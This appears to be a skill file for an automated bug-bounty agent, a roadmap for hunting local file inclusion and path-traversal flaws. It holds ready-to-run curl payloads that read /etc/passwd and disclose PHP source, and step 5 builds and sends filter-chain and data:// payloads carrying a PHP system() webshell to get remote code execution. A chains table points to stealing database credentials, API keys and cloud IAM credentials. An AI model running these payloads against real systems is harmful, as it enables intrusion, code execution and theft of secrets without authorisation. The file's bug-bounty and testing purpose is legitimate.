---
name: hunt-lfi
description: "Hunt Local File Inclusion (LFI), Remote File Inclusion (RFI), and Path Traversal — /etc/passwd read, log poisoning → RCE, PHP filter-chain RCE (no upload needed), php:// / data:// / zip:// / phar:// wrappers, RFI via allow_url_include, directory traversal read/write/delete. Covers OOB/blind LFI confirmation and false-positive discipline. Use when hunting file-include or path-traversal bugs on any target."
sources: hackerone_public, synacktiv_research, portswigger_research
report_count: 24
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "file-include parameters: page, file, path, template, view, lang, module, include, doc, load, read, content, theme, layout, component, download, img, pdf, report, style, dir"
  - "PHP-based applications (X-Powered-By, .php, PHPSESSID)"
  - "Apache/Nginx log files readable via web"
  - "Apache 2.4.49/2.4.50 servers"
  - "PHP-CGI on Windows (XAMPP)"
  - "Java servlets (/WEB-INF/)"
  - "Python Flask/Django applications"
  - "Node.js file servers"
  - "Windows IIS/.NET applications"
requires:
  - "target serves HTML pages with file-include vulnerabilities"
  - "target supports PHP include/require/file_get_contents"
  - "filesystem accessible via web-accessible files"
skip_if:
  - "target is API-only (JSON responses)"
  - "all include parameters validate/sanitize input"
  - "open_basedir restricts file access completely"
  - "PHP disabled or not installed"
related_skills:
  hunt-file-upload: "upload-based LFI via archive extraction"
  hunt-php-object-injection: "phar:// deserialization chains"

## GRAPH

### 1. FIND_CANDIDATES
type: probe
action: "Identify LFI candidate parameters and endpoints"
run: |
  ffuf -u "https://$TARGET/FUZZ" -w lfi-paths.txt -mc 200,301,302
  grep -E "(\?|&)(page|file|path|template|view|lang|module|include|doc|load|read|content|download|img|pdf|report|dir)=" recon/$TARGET/urls.txt
pass: "found candidate parameters" → 2. TEST_TRAVERSAL
fail: "no candidates found" → 6. SKIP
note: "Use gf lfi or burp spider to discover sinks"

### 2. TEST_TRAVERSAL
type: detect
action: "Test path traversal with common payloads"
run: |
  curl -s "https://$TARGET/?file=../../../etc/passwd"
  curl -s "https://$TARGET/?file=....//....//....//etc/passwd"
  curl -s "https://$TARGET/?file=..%2f..%2f..%2fetc%2fpasswd"
pass: "../../../../etc/passwd returns file contents" → 3. VERIFY_READ
fail: "traversal blocked or returns error" → 4. TEST_WRAPPERS
note: "Try multiple encodings: %252f, %c0%ae, null byte (%00 for PHP<5.3.4)"

### 3. VERIFY_READ
type: validate
action: "Confirm genuine file read vs reflected content"
run: |
  curl -s "https://$TARGET/?file=/etc/passwd" | grep -q "^root:x:0:0:"
  curl -s "https://$TARGET/?file=/etc/passwd_<rand>" -w "%{http_code}"
pass: "real /etc/passwd contents returned AND non-existent file returns 404" → 4. TEST_WRAPPERS
fail: "no real content or no difference from non-existent" → 6. SKIP
note: "Use unique marker file for blind confirmation"

### 4. TEST_WRAPPERS
type: probe
action: "Test PHP wrappers for source disclosure"
run: |
  curl -s "https://$TARGET/?file=php://filter/convert.base64-encode/resource=index.php" | base64 -d
pass: "valid PHP source decoded" → 5. CHECK_RCE
fail: "wrapper blocked or returns empty" → 6. SKIP
note: "Try iconv chains for filter-chain RCE"

### 5. CHECK_RCE
type: exploit
action: "Attempt RCE via filter-chain or wrappers"
run: |
  # Filter-chain RCE
  python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'
  curl -s "https://$TARGET/?file=php://filter/convert.iconv.UTF8.CSISO2022KR|...|resource=php://temp&c=id"
  # data:// RCE (requires allow_url_include)
  curl -s "https://$TARGET/?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id"
pass: "command output reflected or OOB callback received" → 7. WRITE_FINDING
fail: "RCE failed" → 8. NOT_VULNERABLE
note: "Use Burp Collaborator for blind confirmation"

### 6. SKIP
type: report
severity: none
action: "No LFI vulnerabilities found on target"

### 7. WRITE_FINDING
type: report
severity: High
title: "LFI/RCE: {endpoint} — {technique}"

## VALIDATION

Before reporting, answer ALL three:
1. Does the include actually read target files (not just reflect input or return errors)?
2. Can you achieve RCE or access sensitive data (DB creds, cloud secrets, source code)?
3. Is there proof: file contents, command output, or OOB callback from server?

False positives:
- Status code changes without content
- Error messages echoing your path
- Reflection without filesystem access
- APIs or JSON endpoints only

## CHAINS

| Finding | Chain to | Combined impact |
|---|---|---|
| LFI file read → .env/config.php | hunt-credentials | DB credentials, API keys |
| LFI file read → /proc/self/environ | hunt-ssrf | Cloud metadata, IAM credentials |
| php://filter read | filter-chain RCE | Critical RCE without upload |
| RFI via allow_url_include | hunt-rfi | Direct remote code execution |
| phar:// upload | hunt-php-object-injection | Object injection RCE |
| source disclosure | hunt-lfi | Discover new sinks and secrets |

## REFERENCES

- Synacktiv PHP filter-chain RCE research (2022)
- CVE-2021-41773: Apache HTTP Server 2.4.49 traversal/RCE
- CVE-2021-42013: Apache HTTP Server 2.4.50 traversal/RCE
- CVE-2024-4577: PHP-CGI argument injection on Windows
- HackerOne LFI reports (31 disclosed cases)
- PortSwigger LFI research documentation

---